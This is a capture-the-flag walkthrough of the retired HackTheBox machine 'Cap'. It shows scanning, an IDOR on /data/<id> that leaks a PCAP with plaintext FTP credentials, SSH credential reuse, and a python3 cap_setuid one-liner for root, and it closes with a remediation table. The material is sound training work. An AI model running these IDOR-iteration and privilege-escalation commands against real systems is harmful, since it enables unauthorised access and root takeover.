---
title: Cap
description: HTB Machine — IDOR to FTP creds, cap_setuid privesc
icon: ship
---

# Cap

## Cap - HTB Machine

{% hint style="info" %}
**TL;DR** — IDOR on `/data/{id}` → `0.pcap` leaks plaintext FTP creds (`nathan:Buck3tH4TF0RM3!`) → SSH reuse → `cap_setuid` on `python3.8` → `os.setuid(0)` → root
{% endhint %}

![Cap machine icon](<../../../../.gitbook/assets/Cap (1).png>)

| OS                   | Difficulty | Released   | Retired | CVE                    |
| -------------------- | ---------- | ---------- | ------- | ---------------------- |
| Linux (Ubuntu 20.04) | Easy       | 2021-06-05 | Yes     | None (logic/misconfig) |

```mermaid
graph LR
    A[Enumeration] --> B["Foothold: IDOR /data/0 → FTP creds"] --> C["User: SSH reuse (nathan)"] --> D["Root: cap_setuid on python3.8"]
```

### Skills Required

* HTTP request/response basics
* PCAP analysis (Wireshark)
* Linux CLI navigation

### Lessons Learned

1. Authorisation ≠ authentication — a login prompt doesn't mean per-resource access is checked.
2. FTP is plaintext — any captured session can leak creds, and reused passwords unlock everything else.
3. `getcap -r /` is a first-class privesc check, same priority as `sudo -l`.
4. Numeric IDs in URLs are always worth iterating — start from 0.

### Tools Used

| Tool             | Purpose                                                |
| ---------------- | ------------------------------------------------------ |
| RustScan / Nmap  | Port discovery + service/version enum                  |
| ffuf             | Directory brute-force on web root                      |
| Wireshark        | Follow TCP stream on leaked PCAP for FTP creds         |
| linpeas / pspy64 | Local enumeration (capabilities flagged, no cron hits) |

### Resources

* IppSec — Cap: [https://www.youtube.com/watch?v=O\_z6o2xuvlw](https://www.youtube.com/watch?v=O_z6o2xuvlw)
* GTFOBins — Python: [https://gtfobins.github.io/gtfobins/python/](https://gtfobins.github.io/gtfobins/python/)
* HackTricks — Linux Capabilities: [https://book.hacktricks.xyz/linux-hardening/privilege-escalation/linux-capabilities](https://book.hacktricks.xyz/linux-hardening/privilege-escalation/linux-capabilities)
* 0xdf — Cap: [https://0xdf.gitlab.io/2021/10/02/htb-cap.html](https://0xdf.gitlab.io/2021/10/02/htb-cap.html)

***

## Enumeration

### Port Scan

```sh
echo "TARGET=<ip>" > .env && source .env
mkdir -p recon exploits loot attachments
rustscan -a $TARGET -r 1-65535 --ulimit 6500 -- -Pn -oN recon/rustscan.txt
PORTS=$(grep -E '^[0-9]+/tcp' recon/rustscan.txt | awk -F'/' '{print $1}' | paste -sd ',')
echo "PORTS=$PORTS" >> .env && source .env
sudo nmap -sC -sV -p $PORTS $TARGET -Pn -oA recon/nmap
```

| Port | Service | Version        | Note                                                   |
| ---- | ------- | -------------- | ------------------------------------------------------ |
| 21   | ftp     | vsftpd 3.0.3   | Anon login disabled; searchsploit = DoS only, dead end |
| 22   | ssh     | OpenSSH 8.2p1  | No known vuln; target for cred reuse                   |
| 80   | http    | Gunicorn/Flask | "Security Dashboard" — primary target                  |

### Website - http/80

```sh
echo "$TARGET cap.htb" | sudo tee -a /etc/hosts
ffuf -u http://$TARGET/FUZZ -w raft-large-directories.txt -mc 200,301,302,303 -fc 404,403 -t 150
```

Found: `data` (302), `ip` (200, runs `ifconfig`), `capture` (redirects → `data`).

Dashboard shows logged-in user `nathan`:

![Dashboard showing logged-in user nathan](<../../../../.gitbook/assets/Cap-3 (1).png>)

"Security Snapshot" captures 5s of traffic, redirects to `/data/<id>` — plain incrementing integer, no ownership check:

![Security Snapshot triggering a capture](<../../../../.gitbook/assets/Cap-7 (1).png>)

***

## Foothold

* **Vuln / CVE:** IDOR on `/data/<id>` — no per-user authorisation on PCAP downloads.
* **Why it works:** App authenticates but never checks whether the requesting session owns the resource ID. Current session was ID 2; ID 0 is an older/other capture with real traffic.

![ID 0 showing 72 packets captured vs near-empty session IDs](<../../../../.gitbook/assets/Cap-8 (1).png>)

```sh
curl http://$TARGET/data/0 -o loot/0.pcap
wireshark loot/0.pcap   # filter: ftp → Follow TCP Stream
```

![Wireshark TCP stream showing FTP login in cleartext](<../../../../.gitbook/assets/Cap-14 (1).png>)

```
USER nathan
PASS Buck3tH4TF0RM3!
230 Login successful.
```

{% hint style="success" %}
`nathan:Buck3tH4TF0RM3!` — reused on SSH
{% endhint %}

```sh
ssh nathan@$TARGET   # Buck3tH4TF0RM3!
```

User flag: `/home/nathan/user.txt`

***

## Privilege Escalation

* **Vector:** `cap_setuid+ep` on `/usr/bin/python3.8`
* **Why it works:** Capabilities grant a binary elevated privileges without full SUID. `cap_setuid` lets any process it spawns call `setuid(0)` directly.

### Local Enumeration

```sh
sudo -l                          # nothing
find / -perm -4000 2>/dev/null   # nothing unusual
getcap -r / 2>/dev/null          # hit:
# /usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
```

![getcap output flagging python3.8](<../../../../.gitbook/assets/Cap-9 (1).png>)

### Privilege Escalation Vector

```sh
python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

![Root shell spawned via os.setuid(0)](<../../../../.gitbook/assets/Cap-10 (1).png>)

Root shell as `root@cap`. Root flag: `/root/root.txt`

***

## Remediation

| Finding                    | Fix                                                                                                             |
| -------------------------- | --------------------------------------------------------------------------------------------------------------- |
| IDOR on `/data/<id>`       | Random UUID per file + ownership check tied to session/user                                                     |
| FTP creds in plaintext     | Disable plaintext FTP; use FTPS/SFTP                                                                            |
| Credential reuse (FTP→SSH) | Unique passwords per service; SSH keys over passwords; MFA                                                      |
| `cap_setuid` on python3.8  | `setcap -r /usr/bin/python3.8`; split `cap_net_bind_service` off if still needed; audit `getcap -r /` regularly |

***

## Loot

| User   | Secret          | Service | Found in |
| ------ | --------------- | ------- | -------- |
| nathan | Buck3tH4TF0RM3! | FTP/SSH | 0.pcap   |

* [x] user.txt — `<redacted>`
* [x] root.txt — `<redacted>`

### Guided Mode

| Nr | Question                                                          | Answer             |
| -- | ----------------------------------------------------------------- | ------------------ |
| 1  | How many TCP ports are open?                                      | 3                  |
| 2  | Redirect path format `/[something]/[id]` — what is `[something]`? | data               |
| 3  | Can you reach other users' scans?                                 | yes                |
| 4  | ID of PCAP with sensitive data?                                   | 0                  |
| 5  | Protocol in the PCAP with the sensitive data?                     | ftp                |
| 6  | Other service the recovered password works on?                    | ssh                |
| 8  | Binary with abusable capabilities (full path)?                    | /usr/bin/python3.8 |

***

## Reusable

```sh
# IDOR enum reflex: iterate numeric IDs from 0, not from current ID-1
for i in $(seq 0 5); do curl -s http://$TARGET/data/$i -o loot/$i.pcap; done

# Capabilities privesc check — run manually before linpeas
getcap -r / 2>/dev/null

# Instant root via cap_setuid on python
python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

***

## Proof of Pwned

![HTB Pwned screen — #58459, 25 Aug 2025, Retired](<../../../../.gitbook/assets/Cap-15 (1).png>)
